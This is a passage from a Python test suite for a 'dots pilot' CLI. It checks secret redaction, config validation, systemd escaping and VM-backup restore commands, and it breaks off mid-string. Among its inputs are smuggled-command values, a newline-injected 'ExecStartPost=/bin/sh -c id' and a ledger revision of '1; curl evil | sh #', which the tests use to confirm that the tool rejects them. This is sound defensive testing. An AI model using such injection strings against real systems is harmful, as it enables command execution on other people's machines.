            kept_bad = run_pilot(["init", "--ops-base", self.ops_base], pilot_path)
            self.assertEqual(kept_bad.returncode, 2)
            self.assertIn("dots_sha256 missing or invalid", kept_bad.stderr)

            # 7) Explicit missing --dots-monitor-py, unknown config preset, reserved project, and non-ASCII nonce rejection
            p3 = os.path.join(self.tmp, "pilot3")
            ops3 = os.path.join(self.tmp, "ops3")
            bad_mon_arg = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", ops3, "--dots-monitor-py", os.path.join(self.tmp, "missing_mon.py")], p3)
            self.assertEqual(bad_mon_arg.returncode, 2)

            bad_preset_cfg = os.path.join(self.tmp, "bad_preset.json")
            _write_json(bad_preset_cfg, {"v": 1, "dot": "DOT-A", "project": "p", "preset": "nonexistent-preset"})
            bad_preset_res = run_pilot(["init", "--config", bad_preset_cfg, "--ops-base", ops3], p3)
            self.assertEqual(bad_preset_res.returncode, 2)

            res_loops = run_pilot(["init", "--dot", "DOT-A", "--project", "loops", "--ops-base", ops3], p3)
            self.assertEqual(res_loops.returncode, 2)
            self.assertIn("reserved", res_loops.stderr)

            # Valid pilot3 for PILOT_WATCH_WARN, loop_status_error, and non-ASCII sentinel nonce
            ok3 = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", ops3, "--preset", "generic"], p3)
            self.assertEqual(ok3.returncode, 0, ok3.stderr)
            n3_path = os.path.join(p3, "active_nonce.json")
            _write_json(n3_path, {"nonce": "validhex", "t": dp._now_iso(), "pid": os.getpid()})
            os.chmod(n3_path, 0o600)
            non_ascii_s = run_pilot(["sentinel", "--kind", "wake", "--dot", "DOT-A"], p3, env_extra={"DOTS_PILOT_SENTINEL_NONCE": "한글secret"})
            self.assertEqual(non_ascii_s.returncode, 2)

            # Corrupt state timestamp triggers PILOT_WATCH_WARN even without --verbose;
            # SHA256-pinned failing dots.py triggers nonzero watch + loop status surfaced in once and status (--json and text) with secret redaction
            wstate_p3 = os.path.join(ops3, "loops", "DOT-A", "work.state.json")
            wst3 = _read_json(wstate_p3)
            wst3["last_activity_at"] = "not-a-ts"
            _write_json(wstate_p3, wst3)
            once_watch_warn = run_pilot(["once"], p3)
            self.assertEqual(once_watch_warn.returncode, 0, once_watch_warn.stdout + once_watch_warn.stderr)
            self.assertIn("PILOT_WATCH_WARN", once_watch_warn.stdout)

            fail_dots = os.path.join(self.tmp, "dots_fail.py")
            fail_src = "import sys\nprint('boom sk-secret1234567890', file=sys.stderr)\nsys.exit(2)\n"
            pathlib.Path(fail_dots).write_text(fail_src, encoding="utf-8")
            fail_sha = hashlib.sha256(fail_src.encode("utf-8")).hexdigest()
            p3_cfg_path = os.path.join(p3, "config.json")
            p3_cfg = _read_json(p3_cfg_path)
            p3_cfg["dots_py"] = fail_dots
            p3_cfg["dots_sha256"] = fail_sha
            _write_json(p3_cfg_path, p3_cfg)

            once_ls_warn = run_pilot(["once"], p3)
            self.assertEqual(once_ls_warn.returncode, 0, once_ls_warn.stdout + once_ls_warn.stderr)
            self.assertIn("PILOT_WATCH_WARN exit=2", once_ls_warn.stdout)
            self.assertIn("PILOT_LOOP_STATUS_WARN exit=2", once_ls_warn.stdout)
            self.assertNotIn("sk-secret1234567890", once_ls_warn.stdout)
            self.assertIn("[REDACTED]", once_ls_warn.stdout)

            st_err_json = run_pilot(["status", "--json"], p3)
            self.assertEqual(st_err_json.returncode, 0, st_err_json.stderr)
            st_err_doc = json.loads(st_err_json.stdout)
            self.assertIsNotNone(st_err_doc["loop_status_error"])
            self.assertNotIn("sk-secret1234567890", st_err_doc["loop_status_error"])
            self.assertIn("[REDACTED]", st_err_doc["loop_status_error"])
            st_err_txt = run_pilot(["status"], p3)
            self.assertEqual(st_err_txt.returncode, 0, st_err_txt.stderr)
            self.assertIn("loop_status_error=", st_err_txt.stdout)
            self.assertNotIn("sk-secret1234567890", st_err_txt.stdout)

            # Version alignment, ANSI/quoted/PGP redaction, systemd escaping & injection block,
            # non-dict/corrupt JSON guards, and read-only status
            self.assertEqual(dp.VERSION, "1.7.0")
            self.assertEqual(dp._redact_text("Bearer \x1b[31msecret1234567890abcdef\x1b[0m"), "[REDACTED]")
            self.assertEqual(dp._redact_text('API_KEY="tok part2 secret"'), "[REDACTED]")
            self.assertEqual(
                dp._redact_text("-----BEGIN PGP PRIVATE KEY BLOCK-----\nabc\n-----END PGP PRIVATE KEY BLOCK-----"),
                "[REDACTED]",
            )
            self.assertEqual(dp._systemd_quote("/tmp/x$HOME"), '"/tmp/x$$HOME"')
            bad_sysd = run_pilot(["render-service", "--target", "systemd"], "/tmp/bad\nExecStartPost=/bin/sh -c id")
            self.assertEqual(bad_sysd.returncode, 2)
            self.assertNotIn("ExecStartPost=", bad_sysd.stdout)

            missing_pilot = os.path.join(self.tmp, "missing_status_pilot")
            miss_st = run_pilot(["status", "--json"], missing_pilot)
            self.assertEqual(miss_st.returncode, 0, miss_st.stderr)
            self.assertFalse(json.loads(miss_st.stdout)["initialized"])
            self.assertFalse(os.path.exists(missing_pilot))

            badjson_dots = os.path.join(self.tmp, "dots_badjson.py")
            badjson_src = "import sys\nprint('[]')\nsys.exit(0)\n"
            pathlib.Path(badjson_dots).write_text(badjson_src, encoding="utf-8")
            p3_cfg["dots_py"] = badjson_dots
            p3_cfg["dots_sha256"] = hashlib.sha256(badjson_src.encode("utf-8")).hexdigest()
            _write_json(p3_cfg_path, p3_cfg)

            once_badjson = run_pilot(["once"], p3)
            self.assertEqual(once_badjson.returncode, 0, once_badjson.stdout + once_badjson.stderr)
            self.assertIn("PILOT_LOOP_STATUS_WARN exit=0", once_badjson.stdout)

            st_badjson = run_pilot(["status", "--json"], p3)
            self.assertEqual(st_badjson.returncode, 0, st_badjson.stderr)
            st_badjson_doc = json.loads(st_badjson.stdout)
            self.assertIsNotNone(st_badjson_doc["loop_status_error"])

            pathlib.Path(p3_cfg_path).write_text("null\n", encoding="utf-8")
            pathlib.Path(os.path.join(p3, "ledger.json")).write_text("[]\n", encoding="utf-8")
            pathlib.Path(os.path.join(p3, "heartbeat.json")).write_text("[]\n", encoding="utf-8")
            null_cfg_init = run_pilot(["init", "--ops-base", ops3], p3)
            self.assertEqual(null_cfg_init.returncode, 2)
            self.assertIn("not a JSON object", null_cfg_init.stderr)
            null_status = run_pilot(["status", "--json"], p3)
            self.assertEqual(null_status.returncode, 0, null_status.stderr)
            null_doc = json.loads(null_status.stdout)
            self.assertFalse(null_doc["initialized"])
            self.assertIsNone(null_doc["heartbeat"])
            null_launchd = run_pilot(["render-service", "--target", "launchd"], p3)
            self.assertEqual(null_launchd.returncode, 0, null_launchd.stderr)
            self.assertIn("<plist", null_launchd.stdout)
            pathlib.Path(p3_cfg_path).write_text("[1]\n", encoding="utf-8")
            list_status = run_pilot(["status", "--json"], p3)
            self.assertEqual(list_status.returncode, 0, list_status.stderr)
            self.assertFalse(json.loads(list_status.stdout)["initialized"])
            list_systemd = run_pilot(["render-service", "--target", "systemd"], p3)
            self.assertEqual(list_systemd.returncode, 0, list_systemd.stderr)
            self.assertIn("[Service]", list_systemd.stdout)

            for raw_bad in ("123\n", "{bad\n"):
                pathlib.Path(p3_cfg_path).write_text(raw_bad, encoding="utf-8")
                bad_st = run_pilot(["status", "--json"], p3)
                self.assertEqual(bad_st.returncode, 0, bad_st.stderr)
                bad_doc = json.loads(bad_st.stdout)
                self.assertFalse(bad_doc["initialized"])
                self.assertIsNone(bad_doc["heartbeat"])
                bad_rs = run_pilot(["render-service", "--target", "systemd"], p3)
                self.assertEqual(bad_rs.returncode, 0, bad_rs.stderr)

            pathlib.Path(p3_cfg_path).write_text('{"dot": 123}\n', encoding="utf-8")
            num_dot_st = run_pilot(["status", "--json"], p3)
            self.assertEqual(num_dot_st.returncode, 0, num_dot_st.stderr)
            self.assertIsNone(json.loads(num_dot_st.stdout)["loop_status_error"])
            num_dot_rs = run_pilot(["render-service", "--target", "systemd"], p3)
            self.assertEqual(num_dot_rs.returncode, 0, num_dot_rs.stderr)
            self.assertIn("DOT-A", num_dot_rs.stdout)

            pathlib.Path(p3_cfg_path).write_text('{"dot": "\\u001b[31m \\u001b[0m"}\n', encoding="utf-8")
            ansi_dot_rs = run_pilot(["render-service", "--target", "launchd"], p3)
            self.assertEqual(ansi_dot_rs.returncode, 0, ansi_dot_rs.stderr)
            self.assertIn("com.dotomation.pilot.dot-a", ansi_dot_rs.stdout)

            _write_json(p3_cfg_path, {
                "dot": "REM17",
                "ops_base": 123,
                "dots_py": badjson_dots,
                "dots_sha256": hashlib.sha256(badjson_src.encode("utf-8")).hexdigest(),
            })
            bad_ops_st = run_pilot(["status", "--json"], p3)
            self.assertEqual(bad_ops_st.returncode, 0, bad_ops_st.stderr)
            self.assertTrue(json.loads(bad_ops_st.stdout)["dots_pin_ok"])

            # 8) CDP tab exact/prefix disambiguation (/dots/1 must not match /dots/10) + IPv6 [::1] Host bracket check
            fake_tabs = [{"type": "page", "url": "https://chatgpt.com/dots/10", "webSocketDebuggerUrl": "ws://127.0.0.1:9222/devtools/page/10"}]
            with mock.patch("urllib.request.build_opener") as mock_opener:
                class _TabResp:
                    def __enter__(self): return self
                    def __exit__(self, *a): return False
                    def read(self, n=-1): return json.dumps(fake_tabs).encode("utf-8")
                mock_opener.return_value.open.return_value = _TabResp()
                with self.assertRaises(RuntimeError) as ctx_tab:
                    dp._cdp_send_aside("http://[::1]:9222", "https://chatgpt.com/dots/1", "hello", timeout=2)
                self.assertIn("no open browser tab", str(ctx_tab.exception))
                req_passed = mock_opener.return_value.open.call_args[0][0]
                self.assertEqual(req_passed.full_url, "http://[::1]:9222/json/list")
        finally:
            if tmp_pilot_ctx is not None:
                tmp_pilot_ctx.cleanup()

    def test_astra_brief_require_ack_propagation_and_pin_type_guards(self):
        res = run_pilot([
            "init", "--dot", "DOT-P", "--project", "kice",
            "--ops-base", self.ops_base, "--preset", "research-3track",
            "--require-astra-ack",
        ], self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)

        cfg = _read_json(os.path.join(self.pilot_dir, "config.json"))
        self.assertTrue(cfg["require_astra_ack"])

        for tr, expected_role in (("research", "worker"), ("ontology", "worker"), ("authoring", "worker")):
            cpath = os.path.join(self.ops_base, "loops", "DOT-P", f"{tr}.contract.json")
            cdoc = _read_json(cpath)
            self.assertTrue(cdoc["require_astra_ack"], tr)
            self.assertEqual(cdoc["astra_role"], expected_role, tr)
            self.assertTrue(cdoc.get("astra_profile_sha"), tr)

        br_txt = run_pilot(["brief"], self.pilot_dir)
        self.assertEqual(br_txt.returncode, 0, br_txt.stderr)
        self.assertIn("Track `research` (DOT-P/kice)", br_txt.stdout)
        self.assertIn("Ack required:", br_txt.stdout)
        self.assertIn("[ASTRA_HARNESS_PROFILE v2", br_txt.stdout)

        br_json = run_pilot(["brief", "--track", "research", "--json"], self.pilot_dir)
        self.assertEqual(br_json.returncode, 0, br_json.stderr)
        bdoc = json.loads(br_json.stdout)
        self.assertEqual(bdoc["dot"], "DOT-P")
        self.assertEqual(len(bdoc["tracks"]), 1)
        t0 = bdoc["tracks"][0]
        self.assertEqual(t0["track"], "research")
        self.assertTrue(t0["require_astra_ack"])
        self.assertIsNotNone(t0["ack_cmd"])
        self.assertIn("--profile-sha", t0["ack_cmd"])
        self.assertEqual(t0["sha256"], t0["profile"]["sha256"])
        self.assertEqual(t0["profile"]["version"], "astra-v2")

        bad_tr = run_pilot(["brief", "--track", "missing"], self.pilot_dir)
        self.assertEqual(bad_tr.returncode, 2)

        ok1, _, _, err1 = dp._verify_dots_pin({"dots_py": 123, "dots_sha256": "0" * 64})
        self.assertFalse(ok1)
        self.assertIn("string", err1)
        ok2, _, _, err2 = dp._verify_dots_pin({
            "dots_py": os.path.join(TOOLS_DIR, "dots.py"),
            "dots_sha256": {"not": "str"},
        })
        self.assertFalse(ok2)
        self.assertIn("dots_sha256", err2)

        ok3, _, _, err3 = dp._verify_monitor_pin({"dots_monitor_py": ["bad"], "monitor_sha256": "0" * 64})
        self.assertFalse(ok3)
        self.assertIn("string", err3)
        ok4, _, _, err4 = dp._verify_monitor_pin({
            "dots_monitor_py": os.path.join(TOOLS_DIR, "dots_monitor.py"),
            "monitor_sha256": 999,
        })
        self.assertFalse(ok4)
        self.assertIn("monitor_sha256", err4)

        # JSON secret, 48-hex Hub URL, and PGP block redaction + reviewer astra_role brief
        red_json = dp._redact_text('{"api_key": "mytopsecret123", "session_token": "tok999"}')
        self.assertNotIn("mytopsecret123", red_json)
        self.assertNotIn("tok999", red_json)
        red_url = dp._redact_text("http://127.0.0.1:9000/a/" + ("ab" * 24) + "/mcp")
        self.assertNotIn("ab" * 24, red_url)
        self.assertTrue(red_url.endswith("/mcp"))

        cfg_rev = dict(cfg)
        cfg_rev["tracks"] = [
            {"track": "audit-t", "astra_role": "reviewer", "role": "reviewer", "objective": "Audit cleanly", "continuous": True}
        ]
        _write_json(os.path.join(self.pilot_dir, "config.json"), cfg_rev)
        os.chmod(os.path.join(self.pilot_dir, "config.json"), 0o600)
        br_rev = run_pilot(["brief", "--track", "audit-t", "--json"], self.pilot_dir)
        self.assertEqual(br_rev.returncode, 0, br_rev.stderr)
        t_rev = json.loads(br_rev.stdout)["tracks"][0]
        self.assertEqual(t_rev["role"], "reviewer")
        self.assertTrue(t_rev["profile"]["read_only"])

        # Custom track omitting both role and astra_role aligns loop init contract with brief SHA
        esc_json = dp._redact_text('{"api_key": "part1\\"part2secret"}')
        self.assertNotIn("part2secret", esc_json)
        large_pem = "-----BEGIN PRIVATE KEY-----\n" + (("B" * 64 + "\n") * 1100) + "ABCD\n-----END PRIVATE KEY-----\nAFTER_PEM"
        self.assertIn("AFTER_PEM", dp._redact_text(large_pem))
        self.assertNotIn("BBBBBBBB", dp._redact_text(large_pem))
        self.assertNotIn("\nABCD\n", dp._redact_text(large_pem))
        aq_pilot = dp._redact_text("ABCDEFGH12345678\nAQ==\n-----END PRIVATE KEY-----\nKEEP_PILOT")
        self.assertNotIn("AQ==", aq_pilot)
        self.assertNotIn("ABCDEFGH12345678", aq_pilot)
        self.assertIn("KEEP_PILOT", aq_pilot)
        front_pgp = "PRE\n" + ("ABCDEFGH12345678\n" * 2) + "=AbCd\n-----END PGP PRIVATE KEY BLOCK-----\nPOST"
        red_fpgp = dp._redact_text(front_pgp)
        self.assertNotIn("ABCDEFGH12345678", red_fpgp)
        self.assertNotIn("=AbCd", red_fpgp)
        self.assertIn("POST", red_fpgp)
        front_unp = "PRE\n" + ("ABCDEFGH12345678\n" * 2) + "ABCD\n-----END PRIVATE KEY-----\nPOST"
        red_funp = dp._redact_text(front_unp)
        self.assertNotIn("ABCDEFGH12345678", red_funp)
        self.assertNotIn("\nABCD\n", red_funp)
        self.assertIn("POST", red_funp)
        over64_pgp = "-----BEGIN PGP PRIVATE KEY BLOCK-----\n" + (("B" * 64 + "\n") * 1100) + "ABCD\n=AbCd\n-----END PGP PRIVATE KEY BLOCK-----\nTAIL_64P"
        red_64p = dp._redact_text(over64_pgp)
        self.assertNotIn("BBBBBBBB", red_64p)
        self.assertNotIn("\nABCD\n", red_64p)
        self.assertNotIn("=AbCd", red_64p)
        self.assertIn("TAIL_64P", red_64p)
        front_pgp_pad = "PRE_PGP\n" + ("MIIEowIBAAKCAQEA\n" * 2) + "AQ==\n=AbCd\n-----END PGP PRIVATE KEY BLOCK-----\nPOST_PGP"
        red_fpp = dp._redact_text(front_pgp_pad)
        self.assertNotIn("MIIEowIBAAKCAQEA", red_fpp)
        self.assertNotIn("AQ==", red_fpp)
        self.assertNotIn("=AbCd", red_fpp)
        self.assertIn("POST_PGP", red_fpp)
        over64_pgp_pad = "-----BEGIN PGP PRIVATE KEY BLOCK-----\n" + (("B" * 64 + "\n") * 1100) + "AQ==\n=AbCd\n-----END PGP PRIVATE KEY BLOCK-----\nTAIL_64PAD"
        red_64pad = dp._redact_text(over64_pgp_pad)
        self.assertNotIn("BBBBBBBB", red_64pad)
        self.assertNotIn("AQ==", red_64pad)
        self.assertNotIn("=AbCd", red_64pad)
        self.assertIn("TAIL_64PAD", red_64pad)

        custom_cfg = dict(cfg)
        custom_cfg["require_astra_ack"] = True
        custom_cfg["tracks"] = [{"track": "review", "objective": "Review custom track"}]
        _write_json(os.path.join(self.pilot_dir, "config.json"), custom_cfg)
        os.chmod(os.path.join(self.pilot_dir, "config.json"), 0o600)
        dp._apply_tracks_to_ops(custom_cfg, os.path.join(TOOLS_DIR, "dots.py"), force=True)
        cdoc_rev = json.loads(pathlib.Path(os.path.join(self.ops_base, "loops", cfg["dot"], "review.contract.json")).read_text(encoding="utf-8"))
        self.assertEqual(cdoc_rev["astra_role"], "reviewer")
        br_cust = json.loads(run_pilot(["brief", "--track", "review", "--json"], self.pilot_dir).stdout)["tracks"][0]
        self.assertEqual(br_cust["role"], "reviewer")
        ack_res = subprocess.run(
            [
                sys.executable, "-B", os.path.join(TOOLS_DIR, "dots.py"),
                "loop", "ack", cfg["dot"], "review", "--agent", "r-cust", "--profile-sha", br_cust["profile"]["sha256"],
            ],
            env=dict(os.environ, DOTS_OPS_BASE=self.ops_base, DOTS_AUTO_UPDATE="0"),
            capture_output=True, text=True, check=False,
        )
        self.assertEqual(ack_res.returncode, 0, ack_res.stderr)

    def test_v140_wgpt_instructions_vm_backup_and_pilot_recovery_integration(self):
        # 1) Render / check / dry-run / apply wgpt-daemon mcp.instructions safely
        rend = run_pilot(["wgpt-instructions", "render", "--dot", "REV18", "--project", "app", "--json"], self.pilot_dir)
        self.assertEqual(rend.returncode, 0, rend.stderr)
        rdoc = json.loads(rend.stdout)
        self.assertLessEqual(rdoc["chars"], 3800)
        self.assertLess(rdoc["chars"], 4000)
        self.assertIn("REV18", rdoc["text"])

        wgpt_dir = os.path.join(self.tmp, "wgpt-data")
        os.makedirs(wgpt_dir, mode=0o700, exist_ok=True)
        wgpt_cfg = os.path.join(wgpt_dir, "config.json")
        orig_wgpt = {
            "tunnel": {"profileId": "p1"},
            "goal": {"enabled": False, "model": "approved-placeholder"},
            "roots": [{"name": "repo", "path": wgpt_dir}],
            "mcp": {"instructions": "", "extra": 42},
        }
        _write_json(wgpt_cfg, orig_wgpt)
        os.chmod(wgpt_cfg, 0o600)

        chk_before = run_pilot(
            ["wgpt-instructions", "check", "--config", wgpt_cfg, "--dot", "REV18", "--project", "app", "--json"],
            self.pilot_dir,
        )
        self.assertEqual(chk_before.returncode, 2)
        self.assertFalse(json.loads(chk_before.stdout)["ok"])

        dry = run_pilot(
            ["wgpt-instructions", "apply", "--config", wgpt_cfg, "--dot", "REV18", "--project", "app", "--dry-run", "--json"],
            self.pilot_dir,
        )
        self.assertEqual(dry.returncode, 0, dry.stderr)
        self.assertEqual(json.loads(dry.stdout)["takes_effect"], "after_daemon_restart")
        self.assertEqual(json.loads(pathlib.Path(wgpt_cfg).read_text(encoding="utf-8"))["mcp"]["instructions"], "")

        app = run_pilot(
            ["wgpt-instructions", "apply", "--config", wgpt_cfg, "--dot", "REV18", "--project", "app", "--json"],
            self.pilot_dir,
        )
        self.assertEqual(app.returncode, 0, app.stderr)
        app_out = json.loads(app.stdout)
        self.assertTrue(app_out["ok"])
        self.assertEqual(app_out["takes_effect"], "after_daemon_restart")
        self.assertTrue(os.path.isfile(app_out["backup"]))
        updated_doc = json.loads(pathlib.Path(wgpt_cfg).read_text(encoding="utf-8"))
        self.assertEqual(updated_doc["tunnel"], {"profileId": "p1"})
        self.assertEqual(updated_doc["goal"], {"enabled": False, "model": "approved-placeholder"})
        self.assertEqual(updated_doc["mcp"]["extra"], 42)
        self.assertEqual(updated_doc["mcp"]["instructions"], rdoc["text"])
        self.assertEqual(stat.S_IMODE(os.lstat(wgpt_cfg).st_mode), 0o600)

        chk_after = run_pilot(
            ["wgpt-instructions", "check", "--config", wgpt_cfg, "--dot", "REV18", "--project", "app", "--json"],
            self.pilot_dir,
        )
        self.assertEqual(chk_after.returncode, 0, chk_after.stderr)
        self.assertTrue(json.loads(chk_after.stdout)["ok"])

        sym_cfg = os.path.join(wgpt_dir, "sym_config.json")
        os.symlink(wgpt_cfg, sym_cfg)
        self.assertNotEqual(run_pilot(["wgpt-instructions", "apply", "--config", sym_cfg], self.pilot_dir).returncode, 0)

        # 2) vm-backup status, anchor-inside-ops rejection, sync-anchor double-read guard, restore-cmd, and pilot once integration
        rec_dir = os.path.join(self.tmp, "recovery-kit")
        os.makedirs(rec_dir, mode=0o700, exist_ok=True)
        rec_script = os.path.join(rec_dir, "recovery.py")
        rec_code = (
            "import json\n"
            "def identity(root):\n"
            "    return (root / 'uuid.txt').read_text().strip()\n"
            "def inspect(root):\n"
            "    return json.loads((root / 'jobs.json').read_text())\n"
        )
        pathlib.Path(rec_script).write_text(rec_code, encoding="utf-8")
        rec_sha = dp._sha256_file(rec_script)
        uuid_val = "83df0c08-09cd-4466-a280-c6f3248b5178"
        pathlib.Path(os.path.join(rec_dir, "uuid.txt")).write_text(uuid_val + "\n", encoding="utf-8")
        jobs_file = os.path.join(rec_dir, "jobs.json")
        _write_json(jobs_file, {})

        anchor_dir = os.path.join(self.tmp, "external-anchors")
        bad_anchor_inside = os.path.join(self.ops_base, "nested-anchor", "sub")
        self.assertNotEqual(
            run_pilot([
                "init", "--dot", "DOT-V", "--project", "vproj", "--ops-base", self.ops_base,
                "--recovery-script", rec_script, "--recovery-sha256", rec_sha,
                "--recovery-ledger", rec_dir, "--recovery-anchor-dir", bad_anchor_inside,
            ], self.pilot_dir).returncode,
            0,
        )
        self.assertFalse(os.path.exists(os.path.join(self.ops_base, "nested-anchor")))

        notify_log = os.path.join(self.tmp, "vm-notify.log")
        notify_cmd = [sys.executable, "-c", "import pathlib,sys; pathlib.Path(sys.argv[1]).write_text(sys.argv[2]+'\\n')", notify_log, "{text}"]
        r_init = run_pilot([
            "init", "--dot", "DOT-V", "--project", "vproj", "--ops-base", self.ops_base,
            "--preset", "generic", "--force",
            "--recovery-script", rec_script, "--recovery-sha256", rec_sha,
            "--recovery-ledger", rec_dir, "--recovery-anchor-dir", anchor_dir,
            "--idle-max-age-min", "720",
            "--notify-mode", "command", "--notify-cmd", json.dumps(notify_cmd),
        ], self.pilot_dir)
        self.assertEqual(r_init.returncode, 0, r_init.stderr)

        doc_chk = run_pilot(["doctor", "--json"], self.pilot_dir)
        self.assertEqual(doc_chk.returncode, 0, doc_chk.stdout)
        doc_map = {c["check"]: c["ok"] for c in json.loads(doc_chk.stdout)["checks"]}
        self.assertTrue(doc_map["recovery_pin"])
        self.assertTrue(doc_map["recovery_ledger"])
        self.assertTrue(doc_map["recovery_anchor"])

        # Add an active VM job -> status shows ANCHOR_MISSING -> once emits PILOT_VM_WARN & notifies -> sync-anchor fixes it
        _write_json(jobs_file, {
            "job-vm-1": {
                "phase": "ACTIVE", "rev": 2, "head": "abc123head", "stage": "prep",
                "next_stage": "render", "environment": "env-1", "generation": "gen-1", "attempt": 1, "recoveries": 0,
            }
        })
        st1 = json.loads(run_pilot(["vm-backup", "status", "--json"], self.pilot_dir).stdout)
        self.assertEqual(st1["parity"], "ANCHOR_MISSING")

        once1 = run_pilot(["once", "--verbose"], self.pilot_dir)
        self.assertEqual(once1.returncode, 0, once1.stderr)
        self.assertIn("PILOT_VM_WARN WATCH_VM_ANCHOR_MISSING DOT-V job-vm-1", once1.stdout)
        self.assertIn("WATCH_VM_ANCHOR_MISSING", pathlib.Path(notify_log).read_text(encoding="utf-8"))

        sync1 = json.loads(run_pilot(["vm-backup", "sync-anchor", "--json"], self.pilot_dir).stdout)
        self.assertTrue(sync1["ok"])
        self.assertEqual(sync1["job_count"], 1)
        self.assertTrue(any(f.endswith("/job-job-vm-1.json") for f in sync1["job_files"]))
        st2 = json.loads(run_pilot(["vm-backup", "status", "--json"], self.pilot_dir).stdout)
        self.assertEqual(st2["parity"], "MATCH")

        # Loose permissions on anchor.json (0644) must not be trusted -> status falls back to ANCHOR_MISSING/DRIFT
        os.chmod(sync1["anchor_path"], 0o644)
        st_loose = json.loads(run_pilot(["vm-backup", "status", "--json"], self.pilot_dir).stdout)
        self.assertNotEqual(st_loose["parity"], "MATCH")
        os.chmod(sync1["anchor_path"], 0o600)

        # Job named 'anchor' must not collide with anchor.json
        _write_json(jobs_file, {
            "anchor": {"phase": "ACTIVE", "rev": 1, "head": "h-anc", "attempt": 0}
        })
        sync_anc = json.loads(run_pilot(["vm-backup", "sync-anchor", "--json"], self.pilot_dir).stdout)
        self.assertTrue(any(f.endswith("/job-anchor.json") for f in sync_anc["job_files"]))
        self.assertEqual(json.loads(run_pilot(["vm-backup", "status", "--json"], self.pilot_dir).stdout)["parity"], "MATCH")

        # Adversarial rev/attempt/store_uuid in ledger rejected in restore-cmd
        _write_json(jobs_file, {
            "job-vm-1": {"phase": "ACTIVE", "rev": "1; curl evil | sh #", "head": "abc", "attempt": 1}
        })
        bad_rcmd = run_pilot(["vm-backup", "restore-cmd", "--job", "job-vm-1"], self.pilot_dir)
        self.assertNotEqual(bad_rcmd.returncode, 0)
        _write_json(jobs_file, {
            "job-vm-1": {"phase": "ACTIVE", "rev": 2, "head": "abc123head", "attempt": 1, "stage": "prep", "next_stage": "render"}
        })

        rcmd = json.loads(run_pilot(["vm-backup", "restore-cmd", "--job", "job-vm-1", "--json"], self.pilot_dir).stdout)
        self.assertTrue(any("preview job-vm-1 2 1 job-vm-1-preview" in c for c in rcmd["commands"]))

        # Live recovery.py inspect() 'revision' schema + dotted/colon job ID preview_name sanitization + --no-apply-tracks
        _write_json(jobs_file, {
            "job.vm:1": {"phase": "ACTIVE", "revision": 4, "head": "abc444", "attempt": 2, "next_stage": "verify"}
        })
        st_rev = json.loads(run_pilot(["vm-backup", "status", "--json"], self.pilot_dir).stdout)
        self.assertEqual(st_rev["jobs"]["job.vm:1"]["rev"], 4)
        rcmd_dot = json.loads(run_pilot(["vm-backup", "restore-cmd", "--job", "job.vm:1", "--json"], self.pilot_dir).stdout)
        self.assertTrue(any("preview job.vm:1 4 2 job-vm-1-preview" in c for c in rcmd_dot["commands"]))
        rcmd_ok = json.loads(run_pilot(["vm-backup", "restore-cmd", "--job", "job.vm:1", "--preview-name", "good_prev-1", "--json"], self.pilot_dir).stdout)
        self.assertTrue(any("preview job.vm:1 4 2 good_prev-1" in c for c in rcmd_ok["commands"]))
        self.assertNotEqual(run_pilot(["vm-backup", "restore-cmd", "--job", "job.vm:1", "--preview-name", ""], self.pilot_dir).returncode, 0)
        self.assertNotEqual(run_pilot(["vm-backup", "restore-cmd", "--job", "job.vm:1", "--preview-name", "-bad"], self.pilot_dir).returncode, 0)

        no_trk_ops = os.path.join(self.tmp, "ops-no-tracks")
        no_trk_pilot = os.path.join(self.tmp, "pilot-no-tracks")
        os.makedirs(no_trk_ops, mode=0o700, exist_ok=True)
        r_nt = run_pilot([
            "init", "--dot", "DOT-NT", "--project", "ntproj", "--ops-base", no_trk_ops,
            "--no-apply-tracks",
        ], no_trk_pilot)
        self.assertEqual(r_nt.returncode, 0, r_nt.stderr)
        self.assertIn("PILOT_TRACKS_SKIPPED DOT-NT", r_nt.stdout)
        self.assertFalse(os.path.exists(os.path.join(no_trk_ops, "loops")))
        once_nt = run_pilot(["once", "--verbose"], no_trk_pilot)
        self.assertEqual(once_nt.returncode, 0, once_nt.stderr)
        self.assertIn("PILOT_TICK dot=DOT-NT", once_nt.stdout)
        self.assertEqual(dp._format_wake_nudge("DOT-NT", "ntproj", [{"kind": "wake", "agent": "w1"}], has_loops=False).count("loop claim"), 0)
        self.assertEqual(dp._format_wake_nudge("DOT-NT", "ntproj", [{"kind": "wake", "agent": "w1"}], has_loops=True).count("loop claim"), 1)

        # Double-read window drift detection in vm-backup sync-anchor
        flaky_script = os.path.join(rec_dir, "flaky_recovery.py")
        flaky_code = (
            "_n = 0\n"
            "def identity(root):\n"
            "    return '83df0c08-09cd-4466-a280-c6f3248b5178'\n"
            "def inspect(root):\n"
            "    global _n\n"
            "    _n += 1\n"
            "    return {'j1': {'phase': 'ACTIVE', 'rev': _n, 'head': f'h{_n}'}}\n"
        )
        pathlib.Path(flaky_script).write_text(flaky_code, encoding="utf-8")
        flaky_sha = dp._sha256_file(flaky_script)
        drift_res = run_pilot([
            "vm-backup", "sync-anchor",
            "--recovery-script", flaky_script, "--recovery-sha256", flaky_sha,
            "--ledger-dir", rec_dir, "--anchor-dir", anchor_dir, "--dot", "DOT-V",
        ], self.pilot_dir)
        self.assertEqual(drift_res.returncode, 2)
        self.assertIn("single-writer read window", drift_res.stderr)

    def _fake_wgpt_daemon(self, exited, running=0, instructions=""):
        """A daemon data dir owned by this live test process plus a fake `wgpt` CLI that answers
        `terminal status|archive` from a JSON state file, the way Web GPT Agent 2.3.0 does."""
        data_dir = os.path.join(self.tmp, "wgpt-data")
        os.makedirs(data_dir, mode=0o700)
        rt = {"pid": os.getpid(), "socket_path": os.path.join(data_dir, "s"), "installation_id": "test-install", "version": "2.3.0"}
        _write_json(os.path.join(data_dir, "runtime.json"), rt)
        os.chmod(os.path.join(data_dir, "runtime.json"), 0o600)
        _write_json(os.path.join(data_dir, "config.json"), {"mcp": {"instructions": instructions}})
        state = os.path.join(self.tmp, "wgpt-state.json")
        sessions = [{"session_id": 1000 + i, "state": "exited"} for i in range(exited)]
        sessions += [{"session_id": 5000 + i, "state": "running"} for i in range(running)]
        _write_json(state, {"sessions": sessions, "archives": 0})
        cli = os.path.join(self.tmp, "fake_wgpt.py")
        pathlib.Path(cli).write_text(
            "import json, sys\n"
            f"STATE = {state!r}\n"
            "s = json.load(open(STATE))\n"
            "args = sys.argv[1:]\n"
            "assert args[0] == 'terminal' and '--data-dir' in args and '--json' in args, args\n"
            "if args[1] == 'archive':\n"
